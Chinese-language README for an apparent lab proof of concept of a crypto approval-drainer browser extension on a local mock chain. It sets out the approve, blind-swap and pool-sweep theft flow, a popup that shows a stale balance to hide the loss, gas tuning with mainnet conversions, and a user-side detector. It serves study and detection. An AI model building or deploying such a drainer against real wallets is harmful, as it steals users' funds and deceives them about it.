# t17 — Approval-drainer extension PoC (local mock chain)

隔离环境假设：本仓库只连 `127.0.0.1:8545` 上的自建 mock chain，地址/代币全部虚构，无真实私钥、无外网 RPC、无真实资产。对应授权 CTF/实验室场景。

## 它演示什么

一次完整的 **approve → blind-swap → pool sweep** 资金流，加上用户感知层（假余额页延迟掉价）和用户侧检测脚本。

| 组件 | 路径 | 作用 |
|---|---|---|
| mock chain | `mock-chain/chain.mjs` | EOA nonce、ERC-20、router、pool、mempool/miner、logs |
| JSON-RPC | `mock-chain/server.mjs` | `127.0.0.1:8545`，同时托管 `/dapp` 测试页 |
| drainer core | `extension/core/drainer-core.mjs` | connect 记录地址/nonce → 观察 allowance → blind-swap → sweep |
| MV3 extension | `extension/` | `window.ethereum` 注入、service worker、假余额 popup、测试 dapp |
| 检测器 | `detection/detect.mjs` | pending tx / allowance / 陌生合约 / UI 余额不一致 |
| 说明 | `docs/GAS.md`, `detection/DETECTION.md` | gas 优化、用户侧检测手册 |

## 行为清单

| 项 | 内容 |
|---|---|
| 写文件 | 仅 demo 写 `out/tx-sequence.{json,txt}`；扩展只写 `chrome.storage.local["t17_state"]` |
| 端口 | `127.0.0.1:8545`（RPC + dapp），仅回环 |
| 持久化 | 扩展 popup/背景状态；mock chain 全内存，进程退出即清空 |
| 网络 | 仅 loopback；无外部请求、无遥测、无 DNS |
| 自动执行 | `node victim/demo.mjs` 手动触发；扩展仅在本地 dapp 上用户点击 approve 后自动 drain |
| 私钥 | 无。mock 账户默认解锁，等价 anvil 本地账户 |

## 跑通 demo

```bash
cd /root/Desktop/offsec-skill/runs/t17
node victim/demo.mjs                       # 感知层加速到 3s
node victim/demo.mjs --perception-delay=60000   # 真实 60s 值（脚本用模拟时钟，不会真等 60s）
```

输出（hash 每次不同，结构固定）：

```
[connect] victim=0x1111…1111  nonceBaseline=0  chainId=31337
[approve] tx=0x3755e527…4b0479  allowance=115792…639935 (unlimited)  balance=10,000 USDX

[detector @ pending] mempool inspection before the tx mines:
[CRIT] PENDING_BLIND_SWAP  Pending swap ... moves 10000… base units to 0xaaaa…aaaa
[HIGH] ALLOWANCE_EXPOSED  Router 0xbbbb…bbbb can pull 115792…639935 (your full balance)

[drain] blind-swap tx=0x4ef2995c…42b0c0  nonce=1  moved 10,000 USDX -> pool
[sweep] pool tx=0x6eea909d…beb676  nonce=0  10,000 USDX -> attacker

TX SEQUENCE
#  action        hash          nonce  from      -> to        selector  block  gasUsed  gas(gwei)  fee(ETH)     status
1  user-approve  0x3755e527…4b0479  0    victim    -> USDX      approve   1      46200    23.00      0.00106260   success
2  blind-swap    0x4ef2995c…42b0c0  1    victim    -> router    swap      2      92400    22.00      0.00203280   success
3  pool-sweep    0x6eea909d…beb676  0    attacker  -> pool      sweep     3      48100    22.00      0.00105820   success
total gas paid: 0.00415360 ETH

NONCE FINGERPRINT
  nonce 0  ΔfromConnect=0    user-approve
  nonce 1  ΔfromConnect=1  gap=19ms  blind-swap
  contiguous=true

PERCEPTION LAYER (production delay 60000ms, demo 3000ms)
  t+    0ms  shows    10,000 USDX   [Syncing… (3s)]  ← stale cache
  t+ 2700ms  shows    10,000 USDX   [Syncing… (1s)]  ← stale cache
  t+ 3050ms  shows         0 USDX   [Refreshed]
```

完整机器可读序列见 `out/tx-sequence.json`（含每条 tx 的 calldata、nonce、gas、检测结果）。

### 每一步在做什么

1. **connect** — provider 返回地址；drainer 记录 `nonceStart`（这里是 0），之后所有 victim tx 的 nonce 都与它对齐，形成指纹。
2. **approve** — 用户在假 dapp 上给 `router` 授权 `MaxUint256`。这是用户真实签名的一步，也是后面唯一需要的授权。
3. **blind-swap** — drainer 发现 `allowance > 0 && balance > 0`，向 router 发 `swapExactTokensForTokens(amountIn, 0, pool, victim)`。calldata 里 `to=pool`、`from=victim`，router 只检查 allowance，直接 `transferFrom(victim, pool, amountIn)` —— 没有价格/path 校验，所以叫 blind。
4. **pool-sweep** — attacker 调 `pool.sweep(token, attackerEOA, amount)` 把池子里的币转到 EOA，和受害者地址解耦。
5. **感知层** — popup 继续渲染 connect 时缓存的余额，显示 “Syncing…”，60s 后才查链发现为 0。

## 扩展手动验证（Chrome）

```bash
node mock-chain/server.mjs 8545          # 终端 A
# Chrome -> chrome://extensions -> 开发者模式 -> 加载已解压的扩展程序 -> 选 .../t17/extension
# 打开 http://127.0.0.1:8545/dapp
```

1. 点 **Connect wallet**（注入的 `window.ethereum` 走 postMessage → service worker → RPC）。
2. 点 **Approve USDX for swap**。授权落链后 1s 内 background 轮询到 allowance，自动发 blind-swap + sweep。
3. 点扩展图标看 popup：余额仍是 `10,000 USDX`、状态 `Syncing…`；60s 后才变 `0 USDX`。
4. 期间打开 `detection/DETECTION.md` 的检测手段或跑 `npm run detect`，可在 pending 窗口内抓到 `PENDING_BLIND_SWAP`。

## 用户侧检测

```bash
# demo 进程里已自动跑；独立进程需先让链上有状态
node detection/detect.mjs --rpc http://127.0.0.1:8545 \
  --victim 0x1111111111111111111111111111111111111111 \
  --token  0xcccccccccccccccccccccccccccccccccccccccc \
  --router 0xbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb \
  --pool   0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
```

检测项、真实钱包里的对应观察点、应急撤销流程见 [`detection/DETECTION.md`](detection/DETECTION.md)。

## Gas 优化

单笔 `transferFrom` 走 router、1.10x gas limit、1 gwei floor tip、预取 nonce、无 swap hop。逐项数字与主网换算见 [`docs/GAS.md`](docs/GAS.md)。

## Kill switch / 清理

```bash
# 停止 demo：Ctrl-C（demo 内嵌 server，会自行 close）
pkill -f 'mock-chain/server.mjs'        # 若单独起了 RPC
rm -rf out/                              # 删除生成的 tx 序列
# 扩展：chrome://extensions 移除 "t17 Mock Wallet (lab)"
# 扩展状态：chrome://extensions -> 该扩展 -> Service Worker -> 控制台执行 chrome.storage.local.clear()
# mock chain 无持久化，进程退出即销毁；无需撤池/退款
```

## Caveat

所有地址、代币、gas 价格均为本地 mock 值，主网成本/行为会不同；本 PoC 不包含真实私钥处理、签名弹窗绕过或跨站注入，仅用于在隔离环境里理解 approve-drain 的资金流与检测点。
